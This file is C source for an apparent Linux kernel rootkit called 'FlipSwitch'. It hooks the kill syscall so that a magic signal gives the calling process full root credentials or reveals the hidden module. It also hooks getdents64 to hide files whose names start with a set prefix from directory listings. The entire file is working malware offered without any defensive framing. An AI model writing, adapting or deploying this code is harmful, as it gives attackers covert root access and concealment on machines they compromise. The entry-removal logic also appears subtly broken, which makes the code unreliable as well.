// src/hooks.c
#include "flipswitch.h"

asmlinkage long hook_kill(const struct pt_regs *regs) {

    pid_t pid = (pid_t)regs->di;
    int sig = (int)regs->si;

    if (sig == MAGIC_SIG) {
        pr_info("FlipSwitch: ROOT REQUEST from PID %d\n", current->pid);
        
        struct cred *new_creds = prepare_creds_ptr();
        if (new_creds) {
            new_creds->uid.val = new_creds->gid.val = 0;
            new_creds->euid.val = new_creds->egid.val = 0;
            new_creds->suid.val = new_creds->sgid.val = 0;
            new_creds->fsuid.val = new_creds->fsgid.val = 0;

            commit_creds_ptr(new_creds);
        }
        
        return 0; 
    }

    if (sig == MAGIC_SIG_SHOW) {
        pr_info("FlipSwitch: REVEAL REQUEST from PID %d\n", current->pid);
        show_module();
        return 0;
    }

    return ((asmlinkage long (*)(const struct pt_regs *))sys_kill_addr)(regs);
}

asmlinkage long hook_getdents64(const struct pt_regs *regs) {

    struct linux_dirent64 __user *dirent = (struct linux_dirent64 *)regs->si;
    long ret, processed = 0;
    unsigned long error;
    
    ret = ((asmlinkage long (*)(const struct pt_regs *))sys_getdents_addr)(regs);
    
    if (ret <= 0) return ret;

    struct linux_dirent64 *kdirent = kzalloc(ret, GFP_KERNEL);
    if (!kdirent) return ret;

    error = copy_from_user(kdirent, dirent, ret);
    if (error) {
        kfree(kdirent);
        return ret;
    }

    struct linux_dirent64 *cur = kdirent;
    struct linux_dirent64 *prev = NULL;
    
    while (processed < ret) {
        unsigned long next_offset = (unsigned long)cur + cur->d_reclen;
        int hide_me = 0;

        if (strncmp(cur->d_name, HIDDEN_PREFIX, strlen(HIDDEN_PREFIX)) == 0) {
            hide_me = 1;
        }

        if (hide_me) {
            if (prev) {
                prev->d_reclen += cur->d_reclen;
            } else {

                long remaining = ret - (processed + cur->d_reclen);
                memmove(cur, (void *)next_offset, remaining);
                ret -= cur->d_reclen;
                continue;
            }
        } else {
            prev = cur;
        }

        processed += cur->d_reclen;
        cur = (struct linux_dirent64 *)next_offset;
    }

    copy_to_user(dirent, kdirent, ret);
    kfree(kdirent);
    
    return ret;
}